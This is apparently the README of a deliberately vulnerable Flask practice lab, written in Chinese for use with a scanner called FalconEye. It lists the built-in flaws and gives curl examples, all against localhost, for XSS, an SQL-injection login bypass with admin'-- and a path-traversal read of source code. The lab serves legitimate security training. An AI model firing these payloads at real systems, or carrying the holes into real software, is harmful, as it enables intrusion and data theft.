# 自建靶场 (Intentional Vulnerable App)

一个刻意内置多种经典 Web 漏洞的 Flask 应用，用于配合 FalconEye 扫描练习。

## 启动

```bash
cd lab
../venv/Scripts/python app.py     # 监听 http://127.0.0.1:5000
```

## 内置漏洞

| 漏洞类型 | 路径 | 说明 |
|---|---|---|
| 反射型 XSS | `/search?q=` | 输入原样回显，未做 HTML 编码 |
| SQL 注入 (GET) | `/user?id=` | 字符串拼接 SQL，可用 sqlmap |
| SQL 注入 (POST) | `/login` | 登录处字符串拼接 |
| 未授权访问 | `/admin` | 无需登录即可访问后台 |
| 目录浏览 | `/files/` | 直接列出目录 |
| 目录遍历 | `/files/<path>` | 未校验路径，可读 `../../app.py` |
| 敏感文件 | `/.env` `/.git/config` `/robots.txt` | 敏感信息泄露 |
| 缺少安全头 | 全局 | 无 HSTS/CSP/X-Frame-Options 等 |

## 手动验证示例

```bash
# XSS
curl "http://127.0.0.1:5000/search?q=<script>alert(1)</script>"

# SQL 注入(万能密码)
curl -X POST http://127.0.0.1:5000/login -d "username=admin'--&password=x"

# 未授权
curl http://127.0.0.1:5000/admin

# 目录遍历读源码
curl --path-as-is "http://127.0.0.1:5000/files/../../app.py"
```

> ⚠️ 仅限本机练习，严禁部署到公网。
